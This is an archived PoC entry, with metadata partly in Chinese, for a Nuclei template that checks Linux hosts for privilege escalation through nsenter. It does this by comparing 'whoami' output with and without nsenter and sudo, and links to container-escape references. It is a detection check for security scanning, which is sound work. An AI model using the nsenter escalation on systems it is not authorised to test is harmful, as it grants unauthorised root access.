---
title: 'privesc-nsenter: Nsenter - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Nsenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-nsenter.yaml
biupoc_url: https://poc.biu.life/ti/hCEHooOXuNQ346mOxTGqrqtlnb7P64Dv2L9uHMlVs8dOZ0Vlxp5hqghX4xOyXpNIxuUwWCLEevwsmYEUAw8tlvU
references:
- https://medium.com/@iramjack8/container-vulnerabilities-part-4-d3bd34af5d24
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_docker_escape_via_nsenter/
- https://redcanary.com/threat-detection-report/techniques/container-escapes/
- https://www.cyberark.com/resources/threat-research-blog/the-route-to-root-container-escape-using-kernel-exploitation
- https://medium.com/@indigoshadowwashere/docker-container-escape-by-exploiting-shared-namespaces-5716409d4d1a
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://kubehound.io/reference/attacks/CE_NSENTER/
- https://blog.1nf1n1ty.team/hacktricks/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation
- https://www.atomicredteam.io/docs/atomics/T1611
---

# privesc-nsenter: Nsenter - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hCEHooOXuNQ346mOxTGqrqtlnb7P64Dv2L9uHMlVs8dOZ0Vlxp5hqghX4xOyXpNIxuUwWCLEevwsmYEUAw8tlvU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nsenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

nsenter is a command-line utility in Linux that allows a user to enter into an existing namespace. It is commonly used for troubleshooting and managing namespaces in containerized environments. By using nsenter, users can enter into a specific namespace and execute commands within that namespace, which can be helpful for various system administration tasks.

## PoC

```yaml
id: privesc-nsenter

info:
  name: Nsenter - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    nsenter is a command-line utility in Linux that allows a user to enter into an existing namespace. It is commonly used for troubleshooting and managing namespaces in containerized environments. By using nsenter, users can enter into a specific namespace and execute commands within that namespace, which can be helpful for various system administration tasks.
  reference:
    - https://gtfobins.github.io/gtfobins/nsenter/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,nsenter,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      nsenter whoami

  - engine:
      - sh
      - bash
    source: |
      sudo nsenter whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100b0fe9d2b38f98694097fd9a21fa5aae8da82af52cc5a08356271f513be48911b02200456e2a5eb63cf7eedb23f5dfdb2a2f451e385fe94a657b9c7dc1a0851ae8b61:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-nsenter-nsenter-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-nsenter-nsenter-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-nsenter.yaml
- https://medium.com/@iramjack8/container-vulnerabilities-part-4-d3bd34af5d24
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_docker_escape_via_nsenter/
- https://redcanary.com/threat-detection-report/techniques/container-escapes/
- https://www.cyberark.com/resources/threat-research-blog/the-route-to-root-container-escape-using-kernel-exploitation
- https://medium.com/@indigoshadowwashere/docker-container-escape-by-exploiting-shared-namespaces-5716409d4d1a
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://kubehound.io/reference/attacks/CE_NSENTER/
- https://blog.1nf1n1ty.team/hacktricks/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation
- https://www.atomicredteam.io/docs/atomics/T1611
